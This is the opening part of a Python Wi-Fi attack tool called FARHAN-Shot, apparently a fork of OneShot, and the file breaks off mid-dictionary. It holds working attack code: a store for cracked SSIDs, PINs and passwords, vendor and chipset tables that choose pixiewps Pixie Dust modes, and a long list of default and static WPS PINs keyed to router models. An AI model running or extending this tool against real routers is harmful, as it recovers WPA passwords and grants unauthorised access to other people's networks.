#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import sys
import subprocess
import os
import tempfile
import shutil
import atexit
import re
import codecs
import socket
import pathlib
import time
import signal as _signal
from datetime import datetime
import collections
import statistics
import csv
import hashlib
import base64
from pathlib import Path
from typing import Dict, Optional
# --- Inbuilt color definitions (from colors.py) ---
red = "\033[1;31m"
green = "\033[1;32m"
yellow = "\033[1;33m"
blue = "\033[1;34m"
magenta = "\033[1;35m"
cyan = "\033[1;36m"
light_gray = "\033[1;37m"
dark_gray = "\033[1;90m"
light_red = "\033[1;91m"
light_green = "\033[1;92m"
light_yellow = "\033[1;93m"
light_blue = "\033[1;94m"
light_magenta = "\033[1;95m"
light_cyan = "\033[1;96m"
white = "\033[1;97m"
reset = "\033[0m"
bg_black = "\033[1;40m"
bg_red = "\033[1;41m"
bg_green = "\033[1;42m"
bg_yellow = "\033[1;43m"
bg_blue = "\033[1;44m"
bg_magenta = "\033[1;45m"
bg_cyan = "\033[1;46m"
bg_light_gray = "\033[1;47m"
RED = red
GREEN = green
YELLOW = yellow
BLUE = blue
MAGENTA = magenta
CYAN = cyan
LIGHT_GRAY = light_gray
DARK_GRAY = dark_gray
LIGHT_RED = light_red
LIGHT_GREEN = light_green
LIGHT_YELLOW = light_yellow
LIGHT_BLUE = light_blue
LIGHT_MAGENTA = light_magenta
LIGHT_CYAN = light_cyan
WHITE = white
RESET = reset
BG_BLACK = bg_black
BG_RED = bg_red
BG_GREEN = bg_green
BG_YELLOW = bg_yellow
BG_BLUE = bg_blue
BG_MAGENTA = bg_magenta
BG_CYAN = bg_cyan
BG_LIGHT_GRAY = bg_light_gray
bold = "\033[1m"
dim = "\033[2m"
underline = "\033[4m"
blink = "\033[5m"
reverse = "\033[7m"
hidden = "\033[8m"
# --- End of inbuilt color definitions ---

# ── Banner integrity protection ────────────────────────────────────────────────
# Banner data is base64-encoded.  The SHA-256 of the decoded bytes is stored in
# _BANNER_SIG.  Any modification to developer information will break the check
# and cause the script to refuse to run.
_BANNER_DATA = (
    b'CntZfSA9PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PXtSfQp7WX0gWypd'
    b'e1J9IHtDfVRvb2wgICAgIDp7Un0ge0d9RkFSSEFOLVNob3R7Un0Ke1l9IFsqXXtSfSB7Q31WZXJz'
    b'aW9uICA6e1J9IHtHfTIuMC4xe1J9CntZfSBbKl17Un0ge0N9QXV0aG9yICAgOntSfSB7R31GQVJI'
    b'QU57Un0Ke1l9IFsqXXtSfSB7Q31HaXRodWIgICA6e1J9IHtHfWdpdGh1Yi5jb20vR3RhamlzYW57'
    b'Un0Ke1l9IFsqXXtSfSB7Q31CYXNlZCBvbiA6e1J9IHtHfU9uZVNob3QgMC4wLjIgKGMpIDIwMTcg'
    b'cm9mbDBye1J9CntZfSA9PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PT09PXtS'
    b'fQo='
)
_BANNER_SIG = 'a4e47ecde650ebd312b390778f78fc2dd81666ec71a85508e0ca6ff5c7cf6d35'


def _verify_banner_integrity():
    """Verify that the banner developer info has not been tampered with."""
    raw = base64.b64decode(_BANNER_DATA)
    if hashlib.sha256(raw).hexdigest() != _BANNER_SIG:
        print("\033[1;31m[!] Integrity check failed: developer information has been tampered with.\033[0m")
        sys.exit(1)


def _load_banner():
    """Decode, verify, and return the coloured banner string."""
    _verify_banner_integrity()
    raw = base64.b64decode(_BANNER_DATA)
    return raw.decode().format(Y=yellow, G=green, C=cyan, R=reset)
# ── End banner protection ──────────────────────────────────────────────────────

ok = f'{green}[{white}+{green}]{reset}'
err = f'{red}[{white}-{red}]{reset}'
ask = f'{cyan}[{white}?{cyan}]{reset}'
info = f'{blue}[{white}i{blue}]{reset}'
warn = f'{yellow}[{white}!{yellow}]{reset}'
p_status = f'{green}[{white}P{green}]{reset}'

# Config loading removed for security - config.txt was empty


def save_entry(ssid, pin, psk, file_path=None):
    """
    Saves the provided ssid, pin, password, and timestamp to the specified file.
    :param ssid: The network SSID to save.
    :param pin: The WPS pin to save.
    :param psk: The WPA password to save.
    :param file_path: Path to the file where the data will be saved.
    """
    try:
        if file_path is None:
            file_path = os.path.join(
                os.path.dirname(os.path.realpath(__file__)), 'store', 'FARHAN-Shot_crack_data.txt'
            )
        if not os.path.exists(file_path):
            os.makedirs(os.path.dirname(file_path), exist_ok=True)
            open(file_path, 'w').close()

        now = datetime.now()
        timestamp = now.strftime("%Y-%m-%d %I:%M:%S %p")

        entry = (
            f"➠ TOOL: FARHAN-Shot by @Gtajisan \n"
            f"➠ SSID: {ssid}\n"
            f"➠ PIN: {pin}\n"
            f"➠ Pass: {psk}\n"
            f"➠ TIME: {timestamp}\n"
            "----------------------------------------\n"
        )

        with open(file_path, "a") as file:
            file.write(entry)
    except Exception:
        pass  # credential save errors must never interrupt the main flow


# ── OUI vendor lookup table (first 6 hex chars of BSSID → brand name) ─────────
_OUI_VENDOR = {
    # TP-Link
    '000CF6': 'TP-Link', '001CDF': 'TP-Link', '002275': 'TP-Link',
    '0022F7': 'TP-Link', '001F1F': 'TP-Link', '00265B': 'TP-Link',
    '1C61B4': 'TP-Link', '50BD5F': 'TP-Link', 'B0BE76': 'TP-Link',
    '50C7BF': 'TP-Link', '9C53CD': 'TP-Link', 'C025A2': 'TP-Link',
    '1C3BF3': 'TP-Link', '3C7A8A': 'TP-Link', '54C80F': 'TP-Link',
    '98DAC4': 'TP-Link', 'C4E984': 'TP-Link', 'B8D50B': 'TP-Link',
    'EC086B': 'TP-Link', 'C006C3': 'TP-Link', '80EA96': 'TP-Link',
    'F4F26D': 'TP-Link', '84EB18': 'TP-Link', '04D4C4': 'TP-Link',
    '5488B6': 'TP-Link', 'D46AA8': 'TP-Link', '78328A': 'TP-Link',
    'C89346': 'TP-Link', '40A5EF': 'TP-Link', '8C59C3': 'TP-Link',
    '30B49E': 'TP-Link', '200BC7': 'TP-Link', '4C9EFF': 'TP-Link',
    # Huawei / Honor
    '00664B': 'Huawei', '087A4C': 'Huawei', '14B968': 'Huawei',
    '2008ED': 'Huawei', '346BD3': 'Huawei', '786A89': 'Huawei',
    '28F10E': 'Huawei', '4CFF61': 'Huawei', '705162': 'Huawei',
    '9C74A7': 'Huawei', 'E88D13': 'Huawei', 'A08CF8': 'Huawei',
    '286ED4': 'Huawei', '34B354': 'Huawei', '40CB00': 'Huawei',
    '48A472': 'Huawei', '54515A': 'Huawei', 'AC853D': 'Huawei',
    'D4B190': 'Huawei', 'E09088': 'Huawei', 'FC48EF': 'Huawei',
    # D-Link
    '14D64D': 'D-Link', '1C7EE5': 'D-Link', '28107B': 'D-Link',
    '84C9B2': 'D-Link', 'B8A386': 'D-Link', 'FC7516': 'D-Link',
    '0014D1': 'D-Link', 'D8EB97': 'D-Link', 'CCB255': 'D-Link',
    '1CBDB9': 'D-Link', '34086E': 'D-Link', '90F652': 'D-Link',
    # ASUS
    '049226': 'ASUS', '04D9F5': 'ASUS', '107B44': 'ASUS',
    '10BF48': 'ASUS', '2C56DC': 'ASUS', '2CFDA1': 'ASUS',
    '38D547': 'ASUS', '50465D': 'ASUS', '6045CB': 'ASUS',
    '74D02B': 'ASUS', 'AC9E17': 'ASUS', 'D850E6': 'ASUS',
    'F832E4': 'ASUS', 'BC3400': 'ASUS', '90E6BA': 'ASUS',
    # Tenda
    'C83A35': 'Tenda', '4CCBB5': 'Tenda', '18D61F': 'Tenda',
    'E8B4C8': 'Tenda', 'CC7DED': 'Tenda', '1040F3': 'Tenda',
    '2C4D54': 'Tenda', 'D0C7C0': 'Tenda', '7CA23E': 'Tenda',
    # ZTE
    '28D18F': 'ZTE', '4C54B9': 'ZTE', '9C4B5F': 'ZTE',
    'BC3F8F': 'ZTE', '48A4D2': 'ZTE', 'B4B362': 'ZTE',
    '0015EB': 'ZTE', '7C4F1E': 'ZTE', '00E0FC': 'ZTE',
    '483CE3': 'ZTE', '703ACB': 'ZTE', '88B111': 'ZTE',
    # Xiaomi / Redmi
    '0C1DAF': 'Xiaomi', '28E31F': 'Xiaomi', '2C0D37': 'Xiaomi',
    '50EC50': 'Xiaomi', '58440E': 'Xiaomi', '74510E': 'Xiaomi',
    '8C97EA': 'Xiaomi', '9C9936': 'Xiaomi', 'A46741': 'Xiaomi',
    'A86006': 'Xiaomi', 'AC77DC': 'Xiaomi', 'B4FB0D': 'Xiaomi',
    'C0EEFB': 'Xiaomi', 'D4970B': 'Xiaomi', 'F4F517': 'Xiaomi',
    'FC64BA': 'Xiaomi', '44F36D': 'Xiaomi', '506A03': 'Xiaomi',
    '64CBD2': 'Xiaomi', '68DF3C': 'Xiaomi', '7849BA': 'Xiaomi',
    'AC4A56': 'Xiaomi', 'D4614E': 'Xiaomi', 'D866B9': 'Xiaomi',
    # Netgear
    '001B2F': 'Netgear', '001E2A': 'Netgear', '20E52A': 'Netgear',
    '28C68E': 'Netgear', '2CB05D': 'Netgear', '30469A': 'Netgear',
    '44944A': 'Netgear', '6CB0CE': 'Netgear', '74446A': 'Netgear',
    '788CB5': 'Netgear', '9C3DCF': 'Netgear', 'C03F0E': 'Netgear',
    'C0FF28': 'Netgear', 'E091F5': 'Netgear', 'A040A0': 'Netgear',
    # Linksys / Cisco
    '001A2B': 'Cisco', '00248C': 'Cisco', '002618': 'Cisco',
    '344DEB': 'Cisco', '7071BC': 'Linksys', 'E06995': 'Linksys',
    'E0CB4E': 'Linksys', '7054F5': 'Linksys', 'C88D28': 'Linksys',
    # Belkin
    '08863B': 'Belkin', '94103E': 'Belkin', 'B4750E': 'Belkin',
    'C05627': 'Belkin', 'EC1A59': 'Belkin',
    # MikroTik
    '2CC8D1': 'MikroTik', '4C5E0C': 'MikroTik', '74AD4A': 'MikroTik',
    'B8690A': 'MikroTik', 'DC2C6E': 'MikroTik', 'E4B021': 'MikroTik',
    # Mercusys (TP-Link sub-brand)
    '10D561': 'Mercusys', '74DADA': 'Mercusys',
    # Comtrend
    '00FCA8': 'Comtrend', '000DB9': 'Comtrend', '285989': 'Comtrend',
    '30D340': 'Comtrend', '4C8093': 'Comtrend', '5CB9C4': 'Comtrend',
    # Sagemcom
    '18A6F7': 'Sagemcom', '44E9DD': 'Sagemcom', '54B80A': 'Sagemcom',
    'B4FBE4': 'Sagemcom', 'E4429A': 'Sagemcom', 'F8D111': 'Sagemcom',
    # Arcadyan / Vodafone
    '00223F': 'Arcadyan', '0016E8': 'Arcadyan', 'C0E6C7': 'Arcadyan',
    # Sercomm / ODM
    '000E8F': 'Sercomm', 'D42122': 'Sercomm', '3C9872': 'Sercomm',
    # AVM FRITZ!Box
    '000B74': 'AVM', '00040E': 'AVM', '2418FD': 'AVM',
    '54D25B': 'AVM', '6810C7': 'AVM', 'AC91A1': 'AVM',
    'BC8504': 'AVM', 'C4818D': 'AVM', '1C740D': 'AVM',
    # Zyxel
    '00A0C5': 'Zyxel', '001349': 'Zyxel', '28247B': 'Zyxel',
    '5C497D': 'Zyxel', 'F4B521': 'Zyxel', 'C87B5B': 'Zyxel',
    'E0D1E8': 'Zyxel', '08366D': 'Zyxel', 'AC3B77': 'Zyxel',
    'B0B2DC': 'Zyxel', 'CC5D4E': 'Zyxel', '486D68': 'Zyxel',
    # Buffalo / Melco
    '00083E': 'Buffalo', '001F3B': 'Buffalo', '001F3F': 'Buffalo',
    '0024A5': 'Buffalo', '089E01': 'Buffalo', '28D244': 'Buffalo',
    '383559': 'Buffalo', 'DC7144': 'Buffalo', 'F47F35': 'Buffalo',
    'F86208': 'Buffalo', '3082EC': 'Buffalo', '2498E3': 'Buffalo',
    # Alcatel-Lucent / Nokia (ISP)
    'ECE74B': 'Alcatel', 'B4A2EB': 'Alcatel', '9CF387': 'Alcatel',
    '485D60': 'Alcatel', 'A41F72': 'Alcatel', '4C7258': 'Alcatel',
    'D83C69': 'Alcatel', '001C15': 'Alcatel', '001D26': 'Alcatel',
    # Technicolor / Thomson / Speedtouch
    '002599': 'Technicolor', '00238B': 'Technicolor', '8CE748': 'Technicolor',
    'B4EB9E': 'Technicolor', '741877': 'Technicolor', 'E02F6D': 'Technicolor',
    'F42153': 'Technicolor', '002624': 'Thomson', '4432C8': 'Thomson',
    '88F7C7': 'Thomson', 'CC03FA': 'Thomson',
    # Vodafone / branded ISP
    '28F52E': 'Vodafone', '70726D': 'Vodafone', '44B74F': 'Vodafone',
    '7C0BC6': 'Vodafone',
    # BT Home Hub / Sky / Virgin
    '701F53': 'BT',   '9CADEF': 'BT',   'A80265': 'BT',
    'F0A2D9': 'BT',   'ACDD3C': 'BT',   '5C899A': 'BT',
    '4CE175': 'Sky',  '78BDA0': 'Sky',  '8C570F': 'Sky',
    'A8608A': 'Sky',  'B0D7C2': 'Sky',  'FC7B02': 'Sky',
    # Arris / Motorola Home
    '001CE5': 'Arris', '001CF3': 'Arris', '0C6AD0': 'Arris',
    '001E58': 'Arris', '00D0BD': 'Arris', '1C1728': 'Arris',
    '00022C': 'Motorola', '000B45': 'Motorola', '001120': 'Motorola',
    '00C001': 'Motorola', '58EFA3': 'Motorola',
    # Actiontec
    '000F66': 'Actiontec', '0012BF': 'Actiontec', '00207B': 'Actiontec',
    '186088': 'Actiontec', '683B1F': 'Actiontec', 'D4050B': 'Actiontec',
    # Gemtek / Askey
    '00904C': 'Gemtek',  '002196': 'Gemtek',  'E48D8C': 'Gemtek',
    # Netcomm
    '000E22': 'Netcomm', 'D4648C': 'Netcomm', 'F014F7': 'Netcomm',
    # Aztech / Billion
    '00215F': 'Aztech',  '7CB0C2': 'Aztech',  'A813C0': 'Aztech',
    '000AE4': 'Billion', '00306C': 'Billion',  'C4C18D': 'Billion',
    # Pace / Bskyb
    '98FBE0': 'Pace', '1CF1CE': 'Pace', '00A0B0': 'Pace',
    # Realtek (chipset reference)
    '00E04C': 'Realtek',
    # MediaTek / Ralink reference designs
    '000C42': 'Ralink', '00173F': 'Ralink',
    # Zhone / DASAN
    '00D053': 'Zhone', '3432C9': 'Zhone',
    '78540E': 'DASAN', 'F812B0': 'DASAN',
    # Upvel / Russian ISP vendors
    '784476': 'Upvel',  'D4BF7F': 'Upvel',  'F8C091': 'Upvel',
    # Sapido
    '001CA3': 'Sapido', 'D8B190': 'Sapido',
    # Edimax
    '801F02': 'Edimax', '74DA38': 'Edimax', '00195B': 'Edimax',
    # Engenius / Senao
    '003A9A': 'Engenius', '788102': 'Engenius',
    # Linksys modern (EA/MR series)
    'C0C1C0': 'Linksys', '18E829': 'Linksys', '20AA4B': 'Linksys',
    # Calix (ISP GPON)
    '000D9D': 'Calix', '0090A9': 'Calix',
    # Tilgin
    '0001A4': 'Tilgin', '001BED': 'Tilgin',
}


def _get_vendor(bssid: str) -> str:
    """Look up the manufacturer name from a BSSID using the OUI table."""
    key = bssid.replace(':', '').upper()[:6]
    return _OUI_VENDOR.get(key, '')


# ── Chipset → optimal pixiewps mode map ────────────────────────────────────────
# When the AP's OUI matches a known chipset family, we try that mode first in
# __runPixiewps rather than going through modes in fixed order.
# 1 = Ralink/MediaTek, 2 = Broadcom, 3 = Realtek/Ralink-2
_CHIPSET_MODE = {
    # Ralink RT2860/RT3070/RT5350 / MediaTek
    '000C42': 1, '74DADA': 1, '4CCBB5': 1, '00904C': 1,
    'C83A35': 1, '18D61F': 1, '1040F3': 1, 'D0C7C0': 1,
    '7CA23E': 1, 'E8B4C8': 1, 'CC7DED': 1, '2C4D54': 1,
    '000B2B': 1, '00173F': 1,
    # Broadcom BCM47xx
    '14D64D': 2, '1C7EE5': 2, 'BCF685': 2, 'ACF1DF': 2,
    '988B5D': 2, 'C8D3A3': 2, '204E7F': 2, '18622C': 2,
    '7C03D8': 2, 'D86CE9': 2, '4C17EB': 2, '001AA9': 2,
    '14144B': 2, 'EC6264': 2,
    # Realtek RTL8186/RTL8196/RTL8881
    '00E04C': 3, '801F02': 3, '007263': 3,
    'E4BEED': 3, '08C6B3': 3, '000EE8': 3,
}


def _chipset_mode_hint(bssid: str) -> Optional[int]:
    """Return the suggested pixiewps mode (1/2/3) for a BSSID, or None."""
    return _CHIPSET_MODE.get(bssid.replace(':', '').upper()[:6])


def _check_pixiewps() -> str | None:
    """Return the pixiewps version string, or None if not installed."""
    try:
        r = subprocess.run(
            ['pixiewps', '--version'],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            encoding='utf-8', errors='replace', timeout=5)
        first_line = (r.stdout or '').strip().splitlines()
        return first_line[0] if first_line else 'pixiewps (version unknown)'
    except FileNotFoundError:
        return None
    except Exception:
        return 'pixiewps (installed)'


def _check_nm_running() -> bool:
    """Return True if NetworkManager is active and may interfere."""
    for cmd in (
        ['systemctl', 'is-active', '--quiet', 'NetworkManager'],
        ['pgrep', '-x', 'NetworkManager'],
    ):
        try:
            if subprocess.run(cmd, stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL, timeout=3).returncode == 0:
                return True
        except Exception:
            pass
    return False


def isAndroid():
    return bool(hasattr(sys, 'getandroidapilevel'))


def _graceful_sigterm(signum, frame):
    """Handle SIGTERM the same way as Ctrl+C — let atexit handlers run."""
    print(f'\n{warn} Caught signal {signum} — shutting down cleanly…')
    raise SystemExit(0)

_signal.signal(_signal.SIGTERM, _graceful_sigterm)

class AndroidNetwork:
    def __init__(self):
        self.ENABLED_SCANNING = 0

    def storeAlwaysScanState(self):
        settings_cmd = ['settings', 'get', 'global', 'wifi_scan_always_enabled']

        try:
            is_scanning_on = subprocess.run(settings_cmd,
                encoding='utf-8', stdout=subprocess.PIPE, stderr=subprocess.PIPE, check=True
            )
            is_scanning_on = is_scanning_on.stdout.strip()

            if is_scanning_on == '1':
                self.ENABLED_SCANNING = 1
        except subprocess.CalledProcessError as e:
            print(f"{err} Error while retrieving scan state: {e}")

    def disableWifi(self, force_disable: bool = False, whisper: bool = False):
        if not whisper:
            print(f'{info} Android: disabling Wi-Fi')

        wifi_disable_scanner_cmd = ['cmd', 'wifi', 'set-wifi-enabled', 'disabled']
        wifi_disable_always_scanning_cmd = ['cmd', '-w', 'wifi', 'set-scan-always-available', 'disabled']

        try:
            subprocess.run(wifi_disable_scanner_cmd, check=True)

            if self.ENABLED_SCANNING == 1 or force_disable:
                subprocess.run(wifi_disable_always_scanning_cmd, check=True)

            time.sleep(3)

        except subprocess.CalledProcessError as e:
            print(f"{err} Error while disabling Wi-Fi: {e}")

    def enableWifi(self, force_enable: bool = False, whisper: bool = False):
        if not whisper:
            print(f'{info} Android: Enabling Wi-Fi')

        wifi_enable_scanner_cmd = ['cmd', 'wifi', 'set-wifi-enabled', 'enabled']
        wifi_enable_always_scanning_cmd = ['cmd', '-w', 'wifi', 'set-scan-always-available', 'enabled']

        try:
            subprocess.run(wifi_enable_scanner_cmd, check=True)

            if self.ENABLED_SCANNING == 1 or force_enable:
                subprocess.run(wifi_enable_always_scanning_cmd, check=True)

        except subprocess.CalledProcessError as e:
            print(f"{err} Error while enabling Wi-Fi: {e}")

            
class NetworkAddress:
    def __init__(self, mac):
        if isinstance(mac, int):
            self._int_repr = mac
            self._str_repr = self._int2mac(mac)
        elif isinstance(mac, str):
            self._str_repr = mac.replace('-', ':').replace('.', ':').upper()
            self._int_repr = self._mac2int(mac)
        else:
            raise ValueError(f'{info} MAC address must be string or integer')

    @property
    def string(self):
        return self._str_repr

    @string.setter
    def string(self, value):
        self._str_repr = value
        self._int_repr = self._mac2int(value)

    @property
    def integer(self):
        return self._int_repr

    @integer.setter
    def integer(self, value):
        self._int_repr = value
        self._str_repr = self._int2mac(value)

    def __int__(self):
        return self.integer

    def __str__(self):
        return self.string

    def __iadd__(self, other):
        self.integer += other
        self.string = self._int2mac(self.integer)
        self._str_repr = self.string
        return self

    def __isub__(self, other):
        self.integer -= other
        self.string = self._int2mac(self.integer)
        self._str_repr = self.string
        return self

    def __eq__(self, other):
        return self.integer == other.integer

    def __ne__(self, other):
        return self.integer != other.integer

    def __lt__(self, other):
        return self.integer < other.integer

    def __gt__(self, other):
        return self.integer > other.integer

    @staticmethod
    def _mac2int(mac):
        return int(mac.replace(':', ''), 16)

    @staticmethod
    def _int2mac(mac):
        mac = hex(mac).split('x')[-1].upper()
        mac = mac.zfill(12)
        mac = ':'.join(mac[i:i+2] for i in range(0, 12, 2))
        return mac

    def __repr__(self):
        return 'NetworkAddress(string={}, integer={})'.format(
            self._str_repr, self._int_repr)


class WPSpin:
    """WPS pin generator"""
    def __init__(self):
        self.ALGO_MAC = 0       # PIN computed purely from MAC address
        self.ALGO_EMPTY = 1     # Empty / blank PIN
        self.ALGO_STATIC = 2    # Hardcoded static PIN value
        self.ALGO_STATIC_DB = 3 # Static PIN(s) loaded from pins.csv at runtime
        self.ALGO_MACSN = 4     # PIN computed from MAC + serial number (SN='' fallback)

        self.algos = {
            'pin24': {'name': '24-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin24},
            'pin28': {'name': '28-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin28},
            'pin32': {'name': '32-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin32},
            'pinDLink': {'name': 'D-Link PIN', 'mode': self.ALGO_MAC, 'gen': self.pinDLink},
            'pinDLink1': {'name': 'D-Link PIN +1', 'mode': self.ALGO_MAC, 'gen': self.pinDLink1},
            'pinASUS': {'name': 'ASUS PIN', 'mode': self.ALGO_MAC, 'gen': self.pinASUS},
            'pinAirocon': {'name': 'Airocon Realtek', 'mode': self.ALGO_MAC, 'gen': self.pinAirocon},
            'pinEmpty': {'name': 'Empty PIN', 'mode': self.ALGO_EMPTY, 'gen': lambda mac: ''},
            'pinCisco': {'name': 'Cisco', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 1234567},
            'pinBrcm1': {'name': 'Broadcom 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 2017252},
            'pinBrcm2': {'name': 'Broadcom 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4626484},
            'pinBrcm3': {'name': 'Broadcom 3', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 7622990},
            'pinBrcm4': {'name': 'Broadcom 4', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6232714},
            'pinBrcm5': {'name': 'Broadcom 5', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 1086411},
            'pinBrcm6': {'name': 'Broadcom 6', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3195719},
            'pinAirc1': {'name': 'Airocon 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3043203},
            'pinAirc2': {'name': 'Airocon 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 7141225},
            'pinDSL2740R': {'name': 'DSL-2740R', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6817554},
            'pinRealtek1': {'name': 'Realtek 1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9566146},
            'pinRealtek2': {'name': 'Realtek 2', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9571911},
            'pinRealtek3': {'name': 'Realtek 3', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4856371},
            'pinUpvel': {'name': 'Upvel', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 2085483},
            'pinUR814AC': {'name': 'UR-814AC', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 4397768},
            'pinUR825AC': {'name': 'UR-825AC', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 529417},
            'pinOnlime': {'name': 'Onlime', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9995604},
            'pinEdimax': {'name': 'Edimax', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3561153},
            'pinThomson': {'name': 'Thomson', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 6795814},
            'pinHG532x': {'name': 'HG532x', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 3425928},
            'pinH108L': {'name': 'H108L', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9422988},
            'pinONO': {'name': 'CBN ONO', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 9575521},
            # TP-Link routers (static PIN generation)
            'pinTLWR741N': {'name': 'TP-Link WR741N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 66870913},
            'pinTLWR841N': {'name': 'TP-Link WR841N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 85075542},
            'pinTLWR842ND': {'name': 'TP-Link WR842ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 55117319},
            'pinTDW8960N': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37211202},
            'pinTDW8960N_90F652DE231B': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 95817149},
            'pinTDW8960N_F8D1117DCC54': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 41441282},
            'pinTDW8960N_90F65248E173': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 20917784},
            'pinTDW8960N_90F65256': {'name': 'TP-Link TD-W8960N', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 56738209},
            'pinTDW8961ND_90F65256935C': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 56738209},
            'pinTDW8961ND_B0487AD5E46D': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 40176451},
            'pinTDW8961ND_B0487AD1CC79': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37493691},
            'pinTDW8961ND_B0487AF0B108': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 57739601},
            'pinTDW8961ND_B0487AD5E7A6': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 40184708},
            'pinTDW8961ND_B0487AD5E066': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 40166148},
            'pinTDW8961ND_F8D118F2DFA': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 93834186},
            'pinTDW8961ND_F8D118F21A3': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 93802598},
            'pinTDW8961ND_B0487AD1D0EB': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37505073},
            'pinTDW8961ND_B0487AF5D82B': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 61116597},
            'pinTDW8961ND_B0487AD1CCCA': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37494506},
            'pinTDW8961ND_B0487AD1CC9E': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37494063},
            'pinTDW8961ND_B0487AD1CAA5': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37489014},
            'pinTDW8961ND_B0487AD1CD68': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37496081},
            'pinTDW8961ND_B0487AD1CCDC9': {'name': 'TP-Link TD-W8961ND', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 37494650},
            # Netgear devices
            'pinNetgearDGN1000': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 19004938},
            'pinNetgearDGN1000_2': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 82234577},
            'pinNetgearDGN1000_3': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 30022645},
            'pinNetgearDGN1000_4': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 32312966},
            'pinNetgearDGN1000_5': {'name': 'Netgear DGN1000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 27334959},
            'pinNetgearWNR2000': {'name': 'Netgear WNR2000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 50292127},
            'pinNetgearDGN2000': {'name': 'Netgear DGN2000', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 38686191},
            'pinNetgearDG834GU': {'name': 'Netgear DG834GU', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 64426679},
            # Belkin devices
            'pinBelkinF9J1102': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 19366838},
            'pinBelkinF9J1102_2': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 87279320},
            'pinBelkinF9J1102_3': {'name': 'Belkin F9J1102 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 83469909},
            'pinBelkinF7D4401': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 15310828},
            'pinBelkinF7D4401_2': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 36323364},
            'pinBelkinF7D4401_3': {'name': 'Belkin F7D4401 v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 17579957},
            'pinBelkinF5D8635': {'name': 'Belkin F5D8635-4v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 12885381},
            'pinBelkinF5D8635_2': {'name': 'Belkin F5D8635-4v1', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 29874590},
            # Netcomm devices
            'pinNetcommNB6Plus4W': {'name': 'Netcomm NB6Plus4W', 'mode': self.ALGO_STATIC, 'gen': lambda mac: 13948696},
